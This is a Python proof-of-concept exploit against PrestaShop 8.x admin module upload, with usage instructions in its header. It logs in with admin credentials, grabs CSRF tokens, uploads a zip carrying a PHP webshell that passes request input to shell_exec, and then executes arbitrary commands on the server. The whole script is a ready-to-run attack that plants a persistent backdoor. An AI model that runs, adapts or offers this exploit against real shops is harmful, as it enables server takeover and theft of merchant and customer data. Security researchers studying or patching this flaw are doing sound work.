#!/usr/bin/env python3
"""
PrestaShop 8.x Admin RCE via Module Upload
Affected: PrestaShop 8.x (tested on 8.2.6)
Endpoint: /admin<rand>/index.php/improve/modules/import

Root cause: The module import endpoint extracts an uploaded zip directly into
_PS_MODULE_DIR_. No path sanitization or file type validation beyond the zip
container. A zip containing modulename/shell.php lands at /modules/modulename/shell.php,
which is web-accessible.

Usage:
  python3 poc_prestashop_admin_rce.py -t http://target.com -a admin676oh8cznyw8mwrkfmn -u admin@example.com -p secret
  python3 poc_prestashop_admin_rce.py -t http://target.com -a admin676oh8cznyw8mwrkfmn -u admin@example.com -p secret --cmd whoami
"""

import argparse
import io
import re
import sys
import time
import zipfile

import requests
import urllib3

urllib3.disable_warnings()

SHELL_PAYLOAD = '<?php if(isset($_REQUEST["cmd"])){echo "<pre>".shell_exec($_REQUEST["cmd"])."</pre>";}?>'


def parse_args():
    p = argparse.ArgumentParser(description="PrestaShop 8.x Admin RCE via Module Upload")
    p.add_argument("-t", "--target",    required=True, help="Base URL (e.g. http://shop.com)")
    p.add_argument("-a", "--admin-dir", required=True, help="Admin directory name (e.g. admin676oh8cznyw8mwrkfmn)")
    p.add_argument("-u", "--username",  required=True, help="Admin email")
    p.add_argument("-p", "--password",  required=True, help="Admin password")
    p.add_argument("--mod-name",   default=None,      help="Module name (auto-generated if omitted)")
    p.add_argument("--shell-name", default="shell.php", help="Shell filename inside module dir")
    p.add_argument("--cmd",        default="id",      help="Command to run after shell is placed")
    p.add_argument("--timeout",    type=int, default=15)
    return p.parse_args()


def admin_sf_url(base, admin_dir, path):
    return f"{base}/{admin_dir}/index.php/{path}"


def login(session, base, admin_dir, username, password, timeout):
    """Log in to the legacy admin, return legacy token string or ''."""
    login_url = f"{base}/{admin_dir}/index.php?controller=AdminLogin"
    r = session.get(login_url, timeout=timeout, verify=False)

    # Extract legacy token from login page
    m = re.search(r'token=([a-f0-9]+)', r.text)
    token = m.group(1) if m else ""

    r = session.post(login_url,
                     data={"email": username, "passwd": password,
                           "back": "", "token": token, "submitLogin": 1},
                     allow_redirects=True, timeout=timeout, verify=False)

    # Confirm login success via header
    if r.headers.get("Login") == "true":
        return True
    if "AdminDashboard" in r.url or "controller=AdminDashboard" in r.url:
        return True

    return False


def get_sf_token(session, base, admin_dir, timeout):
    """Load the module catalog page and extract the Symfony _token."""
    url = admin_sf_url(base, admin_dir, "improve/modules/manage")
    r = session.get(url, timeout=timeout, verify=False)
    m = re.search(r'_token=([A-Za-z0-9_\-]+)', r.text)
    return m.group(1) if m else ""


def build_module_zip(mod_name, shell_name):
    """
    Return a valid PrestaShop module zip:
      modname/modname.php   — required module main class
      modname/shell.php     — webshell
    """
    main_php = f"""<?php
if (!defined('_PS_VERSION_')) exit;
class {mod_name} extends Module {{
    public function __construct() {{
        $this->name = '{mod_name}';
        $this->tab = 'administration';
        $this->version = '1.0.0';
        $this->author = 'researcher';
        $this->need_instance = 0;
        parent::__construct();
        $this->displayName = $this->l('Research');
        $this->description = $this->l('Security research module.');
        $this->ps_versions_compliancy = ['min' => '1.7', 'max' => _PS_VERSION_];
    }}
    public function install() {{ return parent::install(); }}
    public function uninstall() {{ return parent::uninstall(); }}
}}
"""
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zf:
        zf.writestr(f"{mod_name}/{mod_name}.php", main_php)
        zf.writestr(f"{mod_name}/{shell_name}", SHELL_PAYLOAD)
    return buf.getvalue()


def upload_module(session, base, admin_dir, sf_token, mod_name, shell_name, zip_bytes, timeout):
    """POST to /improve/modules/import?_token=<tok> with file_uploaded field."""
    url = admin_sf_url(base, admin_dir, f"improve/modules/import?_token={sf_token}")
    r = session.post(url,
                     files={"file_uploaded": (f"{mod_name}.zip", zip_bytes, "application/zip")},
                     headers={"X-Requested-With": "XMLHttpRequest"},
                     timeout=timeout, verify=False)
    try:
        j = r.json()
    except Exception:
        print(f"  [-] Unexpected response: {r.text[:300]}")
        return False

    if j.get("status"):
        print(f"  [+] {j.get('msg', 'ok')}")
        return True
    else:
        print(f"  [-] Upload failed: {j.get('msg', r.text[:200])}")
        return False


def exec_shell(session, base, mod_name, shell_name, cmd, timeout):
    url = f"{base}/modules/{mod_name}/{shell_name}"
    r = session.get(url, params={"cmd": cmd}, timeout=timeout, verify=False)
    if r.status_code == 200:
        return re.sub(r"<[^>]+>", "", r.text).strip(), url
    return f"HTTP {r.status_code}", url


def main():
    args = parse_args()
    mod_name = args.mod_name or f"resmod{int(time.time()) % 100000}"

    session = requests.Session()
    session.headers["User-Agent"] = "Mozilla/5.0"

    print(f"[*] Target   : {args.target}")
    print(f"[*] Admin dir: {args.admin_dir}")
    print(f"[*] Module   : {mod_name}")
    print(f"[*] Shell    : /modules/{mod_name}/{args.shell_name}")
    print()

    # 1 ── Authenticate ──────────────────────────────────────────────────────
    print("[1] Logging in...")
    if not login(session, args.target, args.admin_dir,
                 args.username, args.password, args.timeout):
        print("[-] Login failed.")
        sys.exit(1)
    print("    [+] Authenticated\n")

    # 2 ── Get Symfony CSRF token ────────────────────────────────────────────
    print("[2] Fetching Symfony _token...")
    sf_token = get_sf_token(session, args.target, args.admin_dir, args.timeout)
    if not sf_token:
        print("[-] Could not extract _token from module catalog page.")
        sys.exit(1)
    print(f"    _token = {sf_token}\n")

    # 3 ── Build and upload module zip ───────────────────────────────────────
    print("[3] Uploading malicious module zip...")
    zip_bytes = build_module_zip(mod_name, args.shell_name)
    if not upload_module(session, args.target, args.admin_dir, sf_token,
                         mod_name, args.shell_name, zip_bytes, args.timeout):
        sys.exit(1)
    print()

    # 4 ── Verify shell ───────────────────────────────────────────────────────
    shell_url = f"{args.target}/modules/{mod_name}/{args.shell_name}"
    print(f"[4] Testing shell at {shell_url} ...")
    output, url = exec_shell(session, args.target, mod_name, args.shell_name,
                             args.cmd, args.timeout)

    if output and "404" not in output.lower():
        print(f"\n[+] RCE CONFIRMED")
        print(f"    Shell URL : {url}?cmd=<command>")
        print(f"    $ {args.cmd}")
        for line in output.splitlines():
            print(f"      {line}")
    else:
        print(f"[?] No output — check manually: {url}?cmd=id")


if __name__ == "__main__":
    main()
